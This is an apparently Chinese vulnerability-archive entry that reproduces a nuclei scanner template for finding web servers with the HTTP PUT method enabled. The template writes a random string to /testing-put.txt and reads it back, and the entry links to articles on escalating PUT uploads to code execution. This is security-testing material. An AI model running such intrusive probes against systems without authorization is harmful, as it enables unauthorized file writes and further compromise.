---
title: 'put-method-enabled: PUT Method Enabled'
cve: ''
severity: 高危
type: ''
vendor: ''
product: put method enabled
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/put-method-enabled.yaml
biupoc_url: https://poc.biu.life/ti/AyPmTwYUBThoksEmF6Vd44RGC4XAMI8TzYtqMeRPe_CbBk8HwLE9HYJQzoWL-ajV9fhrcR8Y
references:
- https://portswigger.net/kb/issues/00100900_http-put-method-is-enabled
- https://medium.com/@sohailahmed0x0/http-put-method-enabled-leading-to-file-upload-9199661d59da
- https://beaglesecurity.com/blog/vulnerability/put-method-enabled.html
- https://www.cobalt.io/vulnerability-wiki/v14-config/put-method-allows-malicious-file-upload
- https://www.acunetix.com/vulnerabilities/web/file-creation-via-http-method-put/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/put-method-enabled.yaml
- https://www.networkintelligence.ai/blogs/owning-enterprise-http-put/
- https://medium.com/cybersecurityservices/exploiting-put-method-asfiya-shaikh-b7487b1cb0e6
- https://infosecwriteups.com/critical-vulnerability-file-upload-to-rce-via-put-method-on-clientapp-cbbd4dc70b33
- https://www.smeegesec.com/2014/10/detecting-and-exploiting-http-put-method.html
---

# put-method-enabled: PUT Method Enabled

> 数据来源：[BiuPoC](https://poc.biu.life/ti/AyPmTwYUBThoksEmF6Vd44RGC4XAMI8TzYtqMeRPe_CbBk8HwLE9HYJQzoWL-ajV9fhrcR8Y) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：put method enabled
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The HTTP PUT method is normally used to upload data that is saved on the server at a user-supplied URL. If enabled, an attacker may be able to place arbitrary, and potentially malicious, content into the application. Depending on the server's configuration, this may lead to compromise of other users (by uploading client-executable scripts), compromise of the server (by uploading server-executable code), or other attacks.

## PoC

```yaml
id: put-method-enabled

info:
  name: PUT Method Enabled
  author: xElkomy
  severity: high
  description: The HTTP PUT method is normally used to upload data that is saved on the server at a user-supplied URL. If enabled, an attacker may be able to place arbitrary, and potentially malicious, content into the application. Depending on the server's configuration, this may lead to compromise of other users (by uploading client-executable scripts), compromise of the server (by uploading server-executable code), or other attacks.
  reference:
    - https://portswigger.net/kb/issues/00100900_http-put-method-is-enabled
  metadata:
    max-request: 2
  tags: injection,misconfig,intrusive,vuln

http:
  - raw:
      - |
        PUT /testing-put.txt HTTP/1.1
        Host: {{Hostname}}
        Content-Type: text/plain

        {{randstr}}
      - |
        GET /testing-put.txt HTTP/1.1
        Host: {{Hostname}}
        Content-Type: text/plain

    matchers:
      - type: dsl
        dsl:
          - 'contains(body_2, "{{randstr}}")'
# digest: 4a0a00473045022100fe96dfecff11661f01c1eb059c2e44541c99e1cc1c17055086f271997260b9c802204866160a8cbaccc2cabbe0d5059f701d906b624b0b7df71a9ee8032ea7e9a07d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_put-method-enabled-put-method-enabled.yaml`](../../pocs/2025/2025_put-method-enabled-put-method-enabled.yaml)


## 参考链接

- https://portswigger.net/kb/issues/00100900_http-put-method-is-enabled
- https://medium.com/@sohailahmed0x0/http-put-method-enabled-leading-to-file-upload-9199661d59da
- https://beaglesecurity.com/blog/vulnerability/put-method-enabled.html
- https://www.cobalt.io/vulnerability-wiki/v14-config/put-method-allows-malicious-file-upload
- https://www.acunetix.com/vulnerabilities/web/file-creation-via-http-method-put/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/put-method-enabled.yaml
- https://www.networkintelligence.ai/blogs/owning-enterprise-http-put/
- https://medium.com/cybersecurityservices/exploiting-put-method-asfiya-shaikh-b7487b1cb0e6
- https://infosecwriteups.com/critical-vulnerability-file-upload-to-rce-via-put-method-on-clientapp-cbbd4dc70b33
- https://www.smeegesec.com/2014/10/detecting-and-exploiting-http-put-method.html
